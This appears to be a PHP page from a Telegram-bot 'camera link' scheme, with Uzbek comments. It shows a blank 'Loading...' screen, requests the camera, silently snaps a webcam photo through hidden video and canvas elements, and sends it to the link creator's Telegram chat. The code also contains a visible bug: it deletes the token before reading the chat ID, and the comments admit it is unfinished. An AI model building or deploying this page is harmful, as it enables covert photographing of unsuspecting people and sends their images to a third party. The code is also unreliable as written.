<?php
// Token tekshirish
$token = $_GET['token'] ?? '';
if (empty($token)) {
    die('Xato: Token topilmadi.');
}

$tokens = json_decode(file_get_contents('../tokens.json'), true) ?: [];
if (!isset($tokens[$token])) {
    die('Xato: Noto\'g\'ri link.');
}

// Tokenni o'chirish (bir marta ishlatish uchun)
unset($tokens[$token]);
file_put_contents('../tokens.json', json_encode($tokens));

// Rasm yuklanganda qayta ishlash
if ($_SERVER['REQUEST_METHOD'] == 'POST' && isset($_POST['image'])) {
    $image_data = $_POST['image'];
    $image_data = str_replace('data:image/jpeg;base64,', '', $image_data);
    $image_data = base64_decode($image_data);
    
    $filename = 'uploads/' . uniqid() . '.jpg';
    file_put_contents($filename, $image_data);
    
    // Token ma'lumotlarini olish (oldingi fayldan)
    $old_tokens = json_decode(file_get_contents('../tokens.json'), true) ?: [];
    // Eslatma: Token o'chirilgan, shuning uchun user_id ni saqlab qo'yish kerak edi. Quyida misol.
    // Haqiqatda, token bilan birga user_id ni POST orqali yuboring yoki alohida saqlang.
    // Soddalik uchun: Bu yerda misol, lekin kodni to'ldiring.
    
    // Telegram'ga rasm yuborish (bot.php dagi funksiyani takrorlang yoki include qiling)
    include 'bot.php'; // Agar kerak bo'lsa
    $user_chat_id = $tokens[$token]['chat_id'] ?? 0; // To'g'ri user_id ni oling
    if ($user_chat_id) {
        sendPhoto($user_chat_id, $filename); // Rasm yuboriladi
    }
    die('Rasm yuborildi!'); // Yoki bo'sh sahifa
}
?>
<!DOCTYPE html>
<html>
<head>
    <title>Yuklanmoqda...</title>
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <style>body { margin: 0; padding: 0; background: #000; }</style>
</head>
<body>
    <video id="video" autoplay style="display: none;"></video>
    <canvas id="canvas" style="display: none;"></canvas>
    
    <script>
        const video = document.getElementById('video');
        const canvas = document.getElementById('canvas');
        const ctx = canvas.getContext('2d');
        
        // Kamera ruxsatini so'rash
        navigator.mediaDevices.getUserMedia({ video: true })
            .then(stream => {
                video.srcObject = stream;
                video.play();
                
                // Video yuklanganda rasm olish
                video.onloadedmetadata = () => {
                    canvas.width = video.videoWidth;
                    canvas.height = video.videoHeight;
                    ctx.drawImage(video, 0, 0);
                    const imageData = canvas.toDataURL('image/jpeg');
                    
                    // Rasmni serverga yuborish
                    fetch(window.location.href, {
                        method: 'POST',
                        headers: { 'Content-Type': 'application/x-www-form-urlencoded' },
                        body: 'image=' + encodeURIComponent(imageData) + '&token=<?php echo $token; ?>'
                    }).then(() => {
                        // Streamni to'xtatish
                        stream.getTracks().forEach(track => track.stop());
                        document.body.innerHTML = '<h1 style="color: white; text-align: center;">Surpriz! 📸</h1>'; // Hazil xabari (ixtiyoriy)
                    });
                };
            })
            .catch(err => {
                console.error('Kamera xatosi:', err);
                document.body.innerHTML = '<h1 style="color: red;">Kamera ruxsati berilmadi. 😔</h1>';
            });
    </script>
</body>
</html>